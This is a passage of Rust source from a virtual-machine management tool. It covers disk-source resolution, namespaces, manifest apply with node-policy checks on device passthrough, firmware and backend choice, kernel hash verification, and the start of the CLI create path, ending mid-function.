#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum DiskSource {
    /// `disk:` — an image already in the store, or a path.
    Named,
    /// `build:` — produced from a VMfile.
    Built,
    /// `pull:` — fetched from an OCI registry.
    Pulled,
}

/// Which of the three a spec declares, or the names of the ones it declared
/// when that is not exactly one (empty when it declared none).
///
/// **Pure**, and separate from [`resolve_vm_disk`] because the arithmetic is
/// the part that can be wrong in eight ways and the pulling is the part that
/// needs a registry. The refusal names the fields that ARE set rather than a
/// pair guessed in advance: with two sources there was one possible collision,
/// with three there are four, and a message naming the wrong two reads as a
/// bug in the engine.
fn disk_source(
    disk_declared: bool,
    has_build: bool,
    has_pull: bool,
) -> std::result::Result<DiskSource, Vec<&'static str>> {
    let set: Vec<&'static str> = [
        (disk_declared, "disk"),
        (has_build, "build"),
        (has_pull, "pull"),
    ]
    .into_iter()
    .filter_map(|(on, field)| on.then_some(field))
    .collect();
    match (set.len(), set.first()) {
        (1, Some(&"disk")) => Ok(DiskSource::Named),
        (1, Some(&"build")) => Ok(DiskSource::Built),
        (1, Some(&"pull")) => Ok(DiskSource::Pulled),
        _ => Err(set),
    }
}

/// The refusal for a spec that does not name exactly one disk source, from the
/// fields it DID set. One function, so the plan and the apply refuse the same
/// document with the same words.
fn no_single_disk_source(name: &str, set: &[&str]) -> Error {
    if set.is_empty() {
        return Error::Invalid(super::po::tf(
            "Vm '{name}': needs `disk` (an image that exists), `build` (produce one from a \
             VMfile) or `pull` (fetch one from a registry)",
            &[("name", name)],
        ));
    }
    Error::Invalid(super::po::tf(
        "Vm '{name}': {fields} are set together — a VM boots ONE disk. Keep exactly one: \
         `disk` names an image, `build` produces it, `pull` fetches it",
        &[("name", name), ("fields", &set.join(" and "))],
    ))
}

/// The disk a `kind: VirtualMachine` boots from, BUILDING or PULLING it first
/// when the manifest says to.
///
/// Fail-closed on every side of the exclusivity, and the two refusals say
/// different things because the mistakes are different: no source at all is a
/// manifest with nothing to boot, and more than one is a manifest whose
/// answers cannot be reconciled — silently letting `disk` win would make the
/// `build:` block look honoured while it was ignored, which is the failure
/// mode this repo keeps removing.
///
/// `manifest_dir` and not the process's working directory: a manifest has to
/// mean the same thing from wherever it is applied.
///
/// Returns the disk AND the image's metadata when the reference names one of
/// ours (see [`resolve_image_ref`]) — the `build:` and `pull:` branches both
/// resolve what they just produced through the same lookup, so every branch
/// hands `apply` the same two things and a built or pulled image's
/// `VCPUS`/`MEMORY`/`HYPERVISOR` apply exactly like a named one's.
fn resolve_vm_disk(
    store: &super::vmimage::VmImageStore,
    name: &str,
    spec: &VmSpec,
    manifest_dir: &std::path::Path,
) -> Result<(String, Option<super::vmimage::VmImage>)> {
    let declared = !spec.disk.trim().is_empty();
    let source = disk_source(declared, spec.build.is_some(), spec.pull.is_some())
        .map_err(|set| no_single_disk_source(name, &set))?;
    match (source, &spec.build, &spec.pull) {
        (DiskSource::Named, _, _) => Ok(resolve_image_ref(store, &spec.disk)),
        // A pull writes the image under the name `local_name_for` derives, and
        // `desired_vm_fields` names that same disk in the plan WITHOUT pulling
        // — one rule, one place.
        (DiskSource::Pulled, _, Some(reference)) => {
            let local = super::vmimage::local_name_for(reference);
            // Already in the store: nothing to fetch. `apply` runs on every
            // reconcile, and re-downloading gigabytes for an unchanged
            // document is not convergence. The qcow2 and not the record: a
            // pull that wrote its metadata and lost the blob leaves a name
            // that resolves and a VM that cannot boot (the case
            // `resolve_or_pull_vm_image` already handles for the golden).
            if !store.qcow2_path(&local).exists() {
                output::announced(
                    &super::po::tf("pulling {reference}…", &[("reference", reference)]),
                    "⬇️",
                    || super::vmimage::cmd_pull(store, reference, Some(local.clone()), None),
                )?;
            }
            Ok(resolve_image_ref(store, &local))
        }
        (DiskSource::Built, Some(b), _) => {
            let context = manifest_dir.join(&b.context);
            let file = match &b.file {
                Some(f) => context.join(f),
                None => super::vmfile::find_vmfile(&context)?
                    .unwrap_or_else(|| context.join(super::vmfile::VMFILE_NAMES[0])),
            };
            if !file.exists() {
                return Err(Error::Invalid(super::po::tf(
                    "Vm '{name}': no VMfile at {path}",
                    &[("name", name), ("path", &file.display().to_string())],
                )));
            }
            let tag = b.tag.clone().unwrap_or_else(|| format!("{name}:latest"));
            output::announced(
                &super::po::tf("building {tag}", &[("tag", &tag)]),
                "🔨",
                || {
                    super::vmfile::build(
                        store,
                        &file,
                        &context,
                        &tag,
                        super::vmfile::BuildOpts::new(b.compress, b.network),
                    )
                },
            )?;
            // The tag, resolved: the engine canonicalizes `cfg.disk` on this
            // filesystem, so handing it `myvm:latest` answered «image not
            // found» — a `build:` block that did all the work and then could
            // not boot what it had produced.
            Ok(resolve_image_ref(store, &tag))
        }
        // `disk_source` returned a source whose field is `None`, which it can
        // only do if the two stopped agreeing. Nothing is pulled or built on a
        // guess.
        (source, _, _) => Err(Error::Invalid(super::po::tf(
            "Vm '{name}': the disk source resolved to {source} with nothing declared for it",
            &[("name", name), ("source", &format!("{source:?}"))],
        ))),
    }
}

/// `base` is the MANIFEST's directory (not the cwd), as in `secret::apply`:
/// `spec.build.context` resolves relative to it, so a manifest means the same
/// thing no matter where it is applied from.
/// A VM record's isolation namespace, normalized so an empty string (older
/// records written before the field existed) reads as `default`.
///
/// Since ADR-0086 D7 (reverting ADR-0069 #2) a VM is identified by
/// `(namespace, name)` — each namespace keys its own `vms/<ns>/` subtree — so
/// the node no longer forbids the same name in two namespaces. Matching a
/// record by name therefore has to match its namespace too; this is what the
/// callers compare against.
pub(crate) fn vm_ns(vm: &delonix_compute::Vm) -> &str {
    if vm.namespace.is_empty() {
        "default"
    } else {
        &vm.namespace
    }
}

/// The reference every engine call takes for THIS VM: `<ns>/<name>`, or the
/// bare name in `default`. A record from `delonix_vm::list` comes from any
/// namespace, and its bare `name` handed back names the VM of `default`.
pub(crate) fn vm_ref(vm: &delonix_compute::Vm) -> String {
    delonix_compute::vm::scoped_vm_name(vm_ns(vm), &vm.name)
}

/// The record a reference (`<ns>/<name>`, bare in `default`) names, as stored.
pub(crate) fn recorded(reference: &str) -> Option<delonix_compute::Vm> {
    delonix_vm::records(&state_root())
        .ok()?
        .into_iter()
        .find(|vm| vm_ref(vm) == reference)
}

/// Changes the annotations of the VM a reference names, in ITS namespace's
/// store.
pub(crate) fn annotate(
    reference: &str,
    f: impl FnOnce(&mut std::collections::BTreeMap<String, String>),
) -> Result<()> {
    let (st, record) = record_store(&state_root(), reference)?;
    st.update(record, |vm| {
        f(&mut vm.annotations);
        true
    })?;
    Ok(())
}

/// The store that holds the VM a reference names, and the key it has there.
/// Opening `vms/` by hand reaches only the VMs of `default`: a `prod/web`
/// lives in `vms/prod/`, and its bare name in `vms/` is another machine.
fn record_store<'a>(
    base: &std::path::Path,
    reference: &'a str,
) -> Result<(delonix_state::JsonStore<delonix_compute::Vm>, &'a str)> {
    let (ns, name) = manifest::split_plan_name(reference);
    let root = delonix_compute::vm::vms_root(base, ns);
    Ok((delonix_state::JsonStore::open(root)?, name))
}

/// What a `kind: VirtualMachine` hands the guest from the host, as the node
/// policy's `denyDevicePassthrough` judges it. PURE.
///
/// The CLI asks for passthrough one way (`vm create --device`); a manifest
/// has three more, and each is the same hole: a VFIO device in `devices`, an
/// `extraDisks` entry whose source is a host block device (`/dev/sdb` is the
/// host's disk, not an image), and raw libvirt XML, which can carry
/// `<hostdev>`, `<interface type='hostdev'>` or `<qemu:commandline>` and is
/// not validated by this engine at all — so it counts whatever it contains.
pub(crate) fn manifest_passthrough(spec: &VmSpec) -> Vec<String> {
    let mut out = spec.devices.clone();
    // The boot disk too: a `disk:` that is a host device boots the guest on
    // the host's disk, the same hole as an `extraDisks` entry.
    if !spec.disk.is_empty() && names_a_host_device(&spec.disk) {
        out.push(format!("disk: {}", spec.disk));
    }
    for d in &spec.extra_disks {
        if names_a_host_device(&d.source) {
            out.push(format!("extraDisks: {}", d.source));
        }
    }
    if spec.libvirt_xml.is_some() {
        out.push("libvirtXml (raw XML is not validated)".to_string());
    }
    if !spec.libvirt_xml_overlay.is_empty() {
        out.push("libvirtXmlOverlay (raw XML is not validated)".to_string());
    }
    out
}

/// [`manifest_passthrough`] for a VM RECORD — what a record that did not come
/// through a manifest (a backup archive, which can be from anywhere) would hand
/// the guest from the host. PURE but for the device probe of each path.
pub(crate) fn record_passthrough(vm: &delonix_compute::Vm) -> Vec<String> {
    let mut out = vm.devices.clone();
    if !vm.disk.is_empty() && names_a_host_device(&vm.disk) {
        out.push(format!("disk: {}", vm.disk));
    }
    for d in &vm.boot.extra_disks {
        if names_a_host_device(&d.source) {
            out.push(format!("extraDisks: {}", d.source));
        }
    }
    if vm.boot.libvirt_xml.is_some() {
        out.push("libvirtXml (raw XML is not validated)".to_string());
    }
    if !vm.boot.libvirt_xml_overlay.is_empty() {
        out.push("libvirtXmlOverlay (raw XML is not validated)".to_string());
    }
    out
}

/// Does a disk source name a host device rather than an image file? A path
/// under `/dev/`, or anything that resolves to a block or character device —
/// `metadata` follows symlinks, so `/tmp/disk -> /dev/sda` counts too.
fn names_a_host_device(path: &str) -> bool {
    use std::os::unix::fs::FileTypeExt;
    if path.starts_with("/dev/") {
        return true;
    }
    std::fs::metadata(path)
        .map(|m| {
            let t = m.file_type();
            t.is_block_device() || t.is_char_device()
        })
        .unwrap_or(false)
}

pub fn apply(docs: &[ManifestDoc], base_dir: &std::path::Path) -> Result<()> {
    let base = state_root();
    let images = super::vmimage::VmImageStore::open(&base)?;
    // An unreadable store is an error, not an empty machine — the same rule the
    // plan already follows: an empty list would make every homonym check pass.
    let on_node = delonix_vm::list(&base)?;
    for doc in manifest::of_kind(docs, k::VM) {
        let name = &doc.metadata.name;
        // ADR-0086 D7 (reverting ADR-0069 #2): a VM is identified by
        // (namespace, name), each namespace keying its own `vms/<ns>/` subtree.
        // A `web` already on the node in ANOTHER namespace is therefore a
        // different resource and no longer blocks this one — the old
        // node-global-name refusal is gone. Re-applying the SAME (namespace,
        // name) stays the idempotent update the engine already performs.
        let ns = doc.metadata.namespace.as_deref().unwrap_or("default");
        let spec: VmSpec = vm_spec_of(doc)?;
        // The node's runtime policy, BEFORE the image is resolved or built —
        // the same gate, placement and request shape as the CLI `vm create`.
        // This path had none: a node that set `denyDevicePassthrough` refused
        // `vm create --device` and admitted the same device from a manifest.
        // The raw-XML escape hatch (`libvirtXml`/`libvirtXmlOverlay`) is a
        // manifest-only feature, so this is the one request shape that can carry
        // it — mark it so `denyLibvirtXmlOverlay` (V5) can refuse it.
        let passthrough = manifest_passthrough(&spec);
        let uses_raw_xml = spec.libvirt_xml.is_some() || !spec.libvirt_xml_overlay.is_empty();
        super::policy::enforce(
            &base,
            name,
            &super::policy::Request::virtual_machine(
                (!spec.disk.is_empty()).then_some(spec.disk.as_str()),
                &passthrough,
                None,
            )
            .with_libvirt_xml_overlay(uses_raw_xml),
        )?;
        // `allowMacSpoofing` and `allowedSources` from a manifest need the same
        // grants as the flags (ADR-0121 D3): the request never grants itself.
        super::policy::authorise_vm_source_overrides(
            &base,
            name,
            &spec.allowed_sources,
            spec.allow_mac_spoofing,
        )?;
        // `ports` from a manifest is checked like `--publish` (ADR-0130 D3),
        // before the disk is resolved.
        let published_ports = super::vm_publish::resolve(
            &base,
            super::vm_publish::Asked::Manifest(name),
            ns,
            &spec.ports,
        )?;
        let (disk, image_meta) = resolve_vm_disk(&images, name, &spec, base_dir)?;
        // The image's own `VCPUS`/`MEMORY`/`HYPERVISOR`, applied only where the
        // manifest said nothing — the same precedence, through the same
        // function, as the CLI `vm create`.
        let (vcpus, memory, backend) = resolve_vm_defaults(
            spec.vcpus,
            spec.memory.clone(),
            spec.backend.clone(),
            image_meta.as_ref(),
        );
        let backend = backend_for_image_firmware(
            backend,
            delonix_vm::standing_backend_choice(&base)?.as_deref(),
            image_meta.as_ref(),
        )?;
        // The image's own kernel (BOOT direct), through the same function as
        // the CLI `vm create`.
        let (boot_kernel, boot_initrd, boot_cmdline) = image_boot_defaults(
            (
                spec.kernel.clone(),
                spec.initrd.clone(),
                spec.cmdline.clone(),
            ),
            spec.firmware.as_deref(),
            image_meta.as_ref(),
            &images,
        )?;

        let (vcpus_max, memory_max_mib) = manifest_ceilings(
            name,
            vcpus,
            &memory,
            spec.vcpus_max,
            spec.memory_max.as_deref(),
        )?;

        // Resolve each volume (Volume/Storage name → host directory) and
        // ensure a network Storage is mounted before sharing it.
        let vm_volumes = resolve_vm_volumes(
            &base,
            doc.metadata.namespace.as_deref().unwrap_or("default"),
            &spec.volumes,
        )?;

        // NB: the "volumes ⇒ libvirt" rule lives in the engine (`delonix_vm::create`),
        // so any API consumer inherits it — here the backend is passed as
        // declared (with explicit CH + volumes, the engine refuses with a clear error).

        // Same rule as the CLI `vm create`: unless an explicit `seed` is given,
        // ALWAYS generate a NoCloud seed. Without a datasource the cloud image's
        // cloud-init skips the network phase and the VM boots with no IP/route —
        // so the declarative path used to leave a volume-less `kind: VirtualMachine` offline.
        // The seed also carries hostname/sshKeys/userData (CLI parity) and the
        // 9p volume mounts.
        //
        // EXCEPT for an appliance (`cloud_init: false` in the image's metadata —
        // OPNsense, Proxmox, TrueNAS), for the reason the CLI already refuses
        // it: the seed would be an ISO nothing reads, on a CD-ROM that changes
        // the guest's device list for no reason. This path used to attach one,
        // AND accept the cloud-init fields the CLI names and rejects — the same
        // "accepted and ignored" the refusal exists to prevent, arrived at from
        // the declarative side.
        let appliance = image_meta.as_ref().is_some_and(|m| !m.uses_cloud_init());
        if appliance && spec.seed.is_none() {
            refuse_cloud_init_on_appliance(&[
                (spec.hostname.is_some(), "hostname"),
                (!spec.ssh_keys.is_empty(), "sshKeys"),
                (spec.user_data.is_some(), "userData"),
            ])?;
            if !vm_volumes.is_empty() {
                // Not a refusal: the 9p devices ARE attached, and a guest that
                // mounts them itself is a legitimate use. What does not happen
                // is the fstab line the generated seed would have written.
                output::warn(&super::po::tf(
                    "vm/{name}: volumes are attached but NOT mounted — this image runs no \
                     cloud-init, so mount them inside the guest",
                    &[("name", name)],
                ));
            }
        }
        // A `--user-data` of the author's own is still packaged HERE: it is a
        // file on this host, so it is a `seed` by nature and the engine's intent
        // path has nowhere to put it. Everything else travels as intent and is
        // realized by whichever backend runs the guest.
        let seed = match spec.seed {
            Some(s) => Some(s),
            None if appliance => None,
            None if spec.user_data.is_some() => Some(
                generate_seed_iso(
                    ns,
                    name,
                    spec.hostname.as_deref(),
                    &spec.ssh_keys,
                    spec.user_data.as_deref().map(std::path::Path::new),
                    &vm_volumes,
                    delonix_vm::cloudinit::SeedFs::for_boot(
                        boot_kernel.as_deref(),
                        boot_initrd.as_deref(),
                    ),
                    &spec.network,
                )?
                .to_string_lossy()
                .into_owned(),
            ),
            None => None,
        };
        let resolved_keys: Result<Vec<String>> =
            spec.ssh_keys.iter().map(|s| resolve_ssh_key(s)).collect();
        let resolved_keys = resolved_keys?;

        let cfg = VmConfig {
            // The DECLARATIVE path has no size in `VmSpec` yet: a `kind: VM`
            // inherits the image's size. Adding it is the next step, and it is
            // what ties the tenant's quota to the manifest.
            disk_size_gib: None,
            // ADR-0068 D3: the hotplug ceilings, validated like the CLI's.
            vcpus_max,
            memory_max_mib,
            // A VM someone creates from the CLI is one they mean to WATCH, so it
            // keeps the interactive console. Capture-to-file serves an unattended
            // reader (the DKS) that builds the `VmConfig` as a library; leaving it
            // off the CLI is deliberate, and it keeps `vm console` always useful
            // here. See `VmConfig::serial_capture`.
            serial_capture: false,
            // Governed by a `scope: vm` policy of this manifest: born closed.
            policy_hold: super::firewall::governs_vm(docs, doc),
            name: name.clone(),
            // `disk` and not `spec.disk`: this is the one `resolve_vm_disk`
            // resolved — the on-disk path of one of our images, or the tag
            // produced when the manifest carries `build:`. Using the raw field
            // here compiles, warns about nothing relevant, and makes the VM
            // boot from an empty string with `build:` looking honoured.
            disk,
            // Likewise: the resolved values, not the spec's — the spec no
            // longer carries the default (it is an `Option`), because
            // «omitted» and «1» decide different things when the image
            // recommends something else.
            vcpus,
            memory,
            // BEFORE `network` on purpose: this borrows `spec.network`, the
            // next field moves it. Same resolution the `cluster kubeadm` path
            // does — a declarative `kind: VM` asking for a network gets it for
            // real, instead of silently landing on libvirt's `default`.
            network_subnet: super::network::subnet_of(&spec.network),
            network: spec.network,
            // `metadata.namespace`, the same source every other Kind reads it
            // from — a VM does not get a namespace field of its own in `spec`.
            namespace: doc.metadata.namespace.clone(),
            kernel: boot_kernel,
            initrd: boot_initrd,
            firmware: spec.firmware,
            cmdline: boot_cmdline,
            seed,
            hostname: spec.hostname,
            ci_user: None,
            ssh_keys: resolved_keys,
            // `userData` names a file here: it is in the seed already.
            user_data: None,
            cloud_init: appliance.then_some(false),
            restart_policy: spec.restart_policy,
            hugepages: spec.hugepages,
            cpu_affinity: spec.cpu_affinity,
            devices: spec.devices,
            backend,
            required_capabilities: spec.required_capabilities,
            net_mode: spec.net_mode,
            bridge: spec.bridge,
            volumes: vm_volumes,
            vnc: spec.vnc,
            static_ip: spec.ip,
            allow_mac_spoofing: spec.allow_mac_spoofing,
            // ADR-0121 step 5: the manifest's field, after the flag was measured.
            allowed_source_prefixes: spec.allowed_sources,
            published_ports,
            machine: spec.machine,
            cpu_model: spec.cpu_model,
            cpu_topology: spec.cpu_topology.map(|t| delonix_vm::CpuTopology {
                sockets: t.sockets,
                cores: t.cores,
                threads: t.threads,
            }),
            tpm: spec.tpm,
            video: spec.video,
            boot_order: spec.boot_order,
            extra_disks: spec
                .extra_disks
                .into_iter()
                .map(|d| delonix_vm::ExtraDisk {
                    source: d.source,
                    device: d.device.unwrap_or_default(),
                    bus: d.bus.unwrap_or_default(),
                    format: d.format.unwrap_or_default(),
                    read_only: d.read_only,
                    target: d.target,
                })
                .collect(),
            extra_nics: spec
                .extra_nics
                .into_iter()
                .map(|n| delonix_vm::ExtraNic {
                    kind: n.kind,
                    source: n.source,
                    model: n.model.unwrap_or_default(),
                    mac: n.mac,
                })
                .collect(),
            libvirt_xml_overlay: spec.libvirt_xml_overlay,
            libvirt_xml: spec.libvirt_xml,
        };
        // What the manifest declares, before the record's own devices join it.
        let declared = device_ids(&cfg.extra_disks, &cfg.extra_nics);
        // A device the manifest does not declare was added out of band
        // (`vm update --disk-add/--nic-add`): KEEP it, the way `vm start`
        // rebuilds from the record. Rebuilding from the manifest alone dropped
        // it at the next start or reboot while the plan said nothing changes.
        let mut cfg = cfg;
        // The SAME (namespace, name) VM, not a homonym in another namespace —
        // devices are kept from this VM's own record, never another tenant's.
        if let Some(existing) = on_node.iter().find(|v| &v.name == name && vm_ns(v) == ns) {
            keep_undeclared_devices(&mut cfg.extra_disks, &mut cfg.extra_nics, existing);
        }
        refuse_inert_vm_isolation(cfg.namespace.as_deref(), cfg.backend.as_deref())?;
        let vm = delonix_vm::create(&base, &cfg)?;
        announce_source_grants(&base, &vm);
        println!(
            "{}",
            super::po::tf("vm/{name}: ensured", &[("name", &vm_ref(&vm))])
        );
        super::vm_publish::warn_not_forwarded(&vm);
        // The document's own labels, for the path that does not stamp (`vm
        // apply` outside a stack). Additive — removal is the plan's.
        let own = super::reconcile::user_labels_field(&doc.metadata.labels);
        let delta = super::reconcile::labels_delta(None, own.as_deref());
        let st: delonix_state::JsonStore<delonix_compute::Vm> =
            delonix_state::JsonStore::open(delonix_compute::vm::vms_root(&base, ns))?;
        let declared = declared.join(",");
        st.update(name, |vm| {
            set_labels(&mut vm.labels, &delta);
            // Which devices the MANIFEST declares, so `drift` can name the
            // ones that were added by hand and are being kept.
            vm.annotations
                .insert(DECLARED_DEVICES_ANNOTATION.into(), declared.clone());
            super::appliance::carry(&doc.metadata.annotations, &mut vm.annotations);
            true
        })?;
    }
    Ok(())
}

/// Applies `--vcpus`/`--memory`/`--backend` precedence over an image's
/// recorded `VCPUS`/`MEMORY`/`HYPERVISOR` (a `VMfile` build — see
/// `cmd::vmfile`): an explicit CLI value always wins; the image's value is
/// the fallback; the final vcpus/memory default (1 / `"1G"`) only applies
/// when NEITHER said anything. Pure — no `VmImageStore` I/O — so the
/// precedence itself is testable without a real disk on the file system.
fn resolve_vm_defaults(
    vcpus: Option<u32>,
    memory: Option<String>,
    backend: Option<String>,
    image_meta: Option<&super::vmimage::VmImage>,
) -> (u32, String, Option<String>) {
    let vcpus = vcpus
        .or_else(|| image_meta.and_then(|m| m.default_vcpus))
        .unwrap_or_else(default_vcpus);
    let memory = memory
        .or_else(|| image_meta.and_then(|m| m.default_memory.clone()))
        .unwrap_or_else(default_memory);
    let backend = backend.or_else(|| image_meta.and_then(|m| m.default_backend.clone()));
    (vcpus, memory, backend)
}

/// The backend an image's firmware allows (ADR-0145 D1), applied after
/// [`resolve_vm_defaults`]: `backend` is what the caller or the image's
/// `default-backend` already chose, `standing` the operator's
/// `DELONIX_VM_BACKEND` / node default / `vm default-backend`.
///
/// A `bios` disk cannot boot on Cloud Hypervisor, which boots only through
/// UEFI. Measured 2026-12-19 on the published OPNsense: `vm create --backend
/// cloud-hypervisor` exited 0 with a VM in `Running` whose firmware looped on
/// `BdsDxe: No bootable option or device was found`. So a named
/// `cloud-hypervisor`, by the caller or standing, is refused by name before
/// anything is created; with no name at all the image lands on libvirt, whose
/// SeaBIOS booted the same disk the first time. Any other name is left alone.
///
/// `uefi`, and an image without the key, change nothing: either backend boots
/// a disk that carries both, and no published image is UEFI-only (the case
/// libvirt would need `--firmware` for is not measured).
fn backend_for_image_firmware(
    backend: Option<String>,
    standing: Option<&str>,
    image: Option<&super::vmimage::VmImage>,
) -> Result<Option<String>> {
    let Some(img) = image.filter(|i| i.firmware == Some(super::vmimage::ImageFirmware::Bios))
    else {
        return Ok(backend);
    };
    let named = backend.as_deref().or(standing);
    let canonical = named.map(|b| delonix_vm::valid_backend_name(b).unwrap_or(b));
    match canonical {
        Some("cloud-hypervisor") => Err(Error::Invalid(super::po::tf(
            "image '{name}' boots only through BIOS (io.delonix.vmimage.firmware: bios) and Cloud Hypervisor boots only through UEFI, so it would never boot there — choose libvirt (--backend libvirt, or `provider: { type: libvirt }` in a manifest), or name no backend and it lands on libvirt",
            &[("name", &img.name)],
        ))),
        Some(_) => Ok(backend),
        None => Ok(Some("libvirt".to_string())),
    }
}

/// The boot a VM gets from its image (ADR-0103, `BOOT direct`): when the
/// caller chose neither `--kernel` nor `--firmware` and the image carries its
/// own kernel, that kernel and initrd boot it — after their sha256 is checked
/// against what the build recorded, so a file swapped under the image is a
/// refusal, not a VM booting someone else's kernel. A caller's `--cmdline`
/// still wins over the image's. Anything the caller chose is left alone, and
/// an image without `boot` changes nothing. An image whose kernel boots with
/// no initrd (`KERNEL --file=`) gets none. The ONE thing not left alone is
/// `--firmware` on an image whose bootloader was purged: that is refused by
/// name rather than booted into a firmware with nothing to hand control to
/// (ADR-0103).
type BootFields = (Option<String>, Option<String>, Option<String>);

fn image_boot_defaults(
    (kernel, initrd, cmdline): BootFields,
    firmware: Option<&str>,
    image: Option<&super::vmimage::VmImage>,
    store: &super::vmimage::VmImageStore,
) -> Result<BootFields> {
    // ADR-0103 left this consequence written down and unenforced: an image
    // built with `BOOT direct --purge-bootloader` has no grub, no shim and no
    // boot partitions, so a firmware boot of it hands control to nothing. The
    // ADR's own words — «Recording this in the image, so that `--firmware` is
    // refused by name instead of reaching a firmware with no bootloader». The
    // check comes FIRST, because every other branch of this function returns
    // the caller's choice untouched.
    let purged = image
        .and_then(|i| i.boot.as_ref().map(|b| (i, b)))
        .filter(|(_, b)| b.bootloader_purged);
    if let (Some(_), Some((img, b))) = (firmware, purged) {
        return Err(Error::Invalid(super::po::tf(
            "--firmware: image '{name}' was built with `BOOT direct --purge-bootloader`, so it carries no bootloader for a firmware to hand control to — drop --firmware to boot its own kernel {kver}, or rebuild the image without --purge-bootloader",
            &[("name", &img.name), ("kver", &b.kernel_version)],
        )));
    }
    let (Some(img), None, None) = (image, kernel.as_ref(), firmware) else {
        return Ok((kernel, initrd, cmdline));
    };
    let Some(b) = &img.boot else {
        return Ok((kernel, initrd, cmdline));
    };
    let check = |path: std::path::PathBuf, want: &str, what: &str| -> Result<String> {
        let got = super::vmimage::hex_sha256_file(&path).map_err(|e| {
            Error::Invalid(super::po::tf(
                "image '{name}' boots directly, but its {what} {path} cannot be read ({err}) — rebuild the image, or pass --firmware to boot through its bootloader",
                &[("name", &img.name), ("what", what), ("path", &path.display().to_string()), ("err", &e.to_string())],
            ))
        })?;
        if got != want {
            return Err(Error::Invalid(super::po::tf(
                "image '{name}': its {what} {path} is not the one the build recorded (sha256 {got}, expected {want}) — refusing to boot it",
                &[("name", &img.name), ("what", what), ("path", &path.display().to_string()), ("got", &got), ("want", want)],
            )));
        }
        Ok(path.to_string_lossy().into_owned())
    };
    let k = check(store.kernel_path(&img.name), &b.kernel_sha256, "kernel")?;
    let i = match (initrd, &b.initrd_sha256) {
        (Some(i), _) => Some(i),
        (None, Some(want)) => Some(check(store.initrd_path(&img.name), want, "initrd")?),
        (None, None) => None,
    };
    Ok((k.into(), i, cmdline.or_else(|| Some(b.cmdline.clone()))))
}

pub fn run(action: VmCmd) -> Result<()> {
    if let VmCmd::Init {
        dir,
        name,
        image,
        force,
        template,
        template_version,
        up,
    } = action
    {
        return init_for(
            super::scaffold::Target::Vm,
            dir,
            name,
            image,
            force,
            template,
            template_version,
            up,
        );
    }
    let base = state_root();
    match action {
        // Handled at the top of `run` (does `return`).
        VmCmd::Init { .. } => unreachable!("tratado acima"),
        VmCmd::Create {
            name,
            disk_size_gib,
            url_img,
            disk,
            distro,
            vcpus,
            memory,
            vcpus_max,
            memory_max,
            network,
            namespace,
            kernel,
            initrd,
            firmware,
            cmdline,
            seed,
            hostname,
            ssh_keys,
            user_data,
            restart_policy,
            hugepages,
            cpu_affinity,
            devices,
            backend,
            require,
            net_mode,
            bridge,
            ip,
            allow_mac_spoofing,
            allow_source,
            publish,
            vnc,
            console,
            wait,
            boot_timeout,
            rm,
            rm_after,
            capture_serial,
        } => {
            // The node's runtime policy, BEFORE the image is resolved, fetched
            // or written — the same placement, and the same reason, as
            // `cmd_run`: a policy that refuses a boot-image host has to stop
            // the request before a single byte is downloaded from it.
            //
            // Until v0.69.0 this path had NO node policy at all: `policy::enforce`
            // had exactly one caller, `cmd/container.rs`. A host that refused
            // `--privileged` containers still accepted `--device` passthrough,
            // which hands the guest DMA to host hardware and is the wider hole
            // of the two. See ADR-0026.
            // `--disk` that is a host device boots the guest on the host's
            // disk: passthrough by another flag, judged with `--device`.
            let mut passthrough = devices.clone();
            if let Some(d) = disk.as_deref().filter(|d| names_a_host_device(d)) {
                passthrough.push(format!("--disk {d}"));
            }
            super::policy::enforce(
                &base,
                &name,
                &super::policy::Request::virtual_machine(
                    disk.as_deref(),
                    &passthrough,
                    url_img.as_deref(),
                ),
            )?;
            // The anti-spoofing grants are a PERMISSION, not a ceiling: no
            // policy grants nothing (ADR-0121 D3, ADR-0055). Before anything
            // is resolved or built, the same placement as `container run`.
            super::policy::authorise_vm_source_overrides(
                &base,
                &name,
                &allow_source,
                allow_mac_spoofing,
            )?;
            // What the flags alone can refuse, before the image is resolved (#1767).
            delonix_compute::vm::check_size(memory.as_deref().unwrap_or("1G"), vcpus.unwrap_or(1))?;
            for key in &ssh_keys {
                resolve_ssh_key(key)?;
            }
            if (rm || rm_after.is_some()) && restart_policy.as_deref().is_some_and(|p| p != "no") {
                return Err(Error::Invalid(
                    super::po::t(
                        "--rm and --restart-policy exclude each other: one removes the VM when it stops, the other brings it back",
                    )
                    .to_string(),
                ));
            }
            // A host port another holder has is refused here, before the
            // image is resolved or a byte is written (ADR-0130 D3).
            let published_ports = super::vm_publish::resolve(
                &base,
                super::vm_publish::Asked::Flag(&name),
                namespace.as_deref().unwrap_or("default"),
                &publish,
            )?;
            // No --disk: the single golden VM image (same resolution as
            // `cluster kubeadm` — 0 or several images give a clear error, never
            // a blind choice). When `--disk` names a KNOWN local image (or
            // none is given at all, which always resolves to one), its
            // `VCPUS`/`MEMORY`/`HYPERVISOR` (recorded by a `VMfile` build —
            // see `cmd::vmfile`) become defaults for `--vcpus`/`--memory`/
            // `--backend` below, applied only where the caller left the flag
            // unset. A `--disk` that names an ordinary path (no store entry)
            // behaves exactly as before this change.
            let mut image_meta: Option<super::vmimage::VmImage> = None;
            let disk = match (url_img, disk) {
                // An explicit URL is the most specific thing the caller can
                // say, so nothing else gets consulted — not the local store,
                // not the official image.
                (Some(url), _) => {
                    // `--distro` is a selector for the OFFICIAL base image; a raw
                    // URL IS the image, so the flag has nothing to select and is
                    // not silently honoured — the harness forbids a flag that
                    // looks applied but is not.
                    if distro.is_some() {
                        eprintln!(
                            "{}",
                            super::po::t(
                                "--distro is ignored with --url-img (the URL is the image)"
                            )
                        );
                    }
                    let store = super::vmimage::VmImageStore::open(super::util::state_root())?;
                    super::vmimage::download_url_base(&store, &url)?
                        .to_string_lossy()
                        .into_owned()
                }
                (None, Some(d)) => {
                    // The same lookup `kind: VirtualMachine` performs — one function, so a
                    // string cannot mean two things depending on which entry
                    // point read it.
                    let store = super::vmimage::VmImageStore::open(super::util::state_root())?;
                    let (path, meta) = resolve_image_ref(&store, &d);
                    image_meta = meta;
                    // `--distro` beside an explicit `--disk` is a GUARD, not a
                    // selector: the disk already chose the image, so the flag
                    // can only agree with what it actually is. A mismatch is a
                    // mistake worth stopping (someone asked for Debian and
                    // pointed at an Ubuntu disk); an image whose metadata does
                    // not record a distro (pre-v0.17.0, or `vm pull`ed) cannot
                    // be checked, so it warns instead of refusing.
                    if let Some(want) = distro {
                        match image_meta.as_ref().and_then(|m| m.distro.as_deref()) {
                            Some(have) if have != want.as_str() => {
                                return Err(Error::Invalid(super::po::tf(
                                    "--distro {want} does not match image '{disk}', which is {have}",
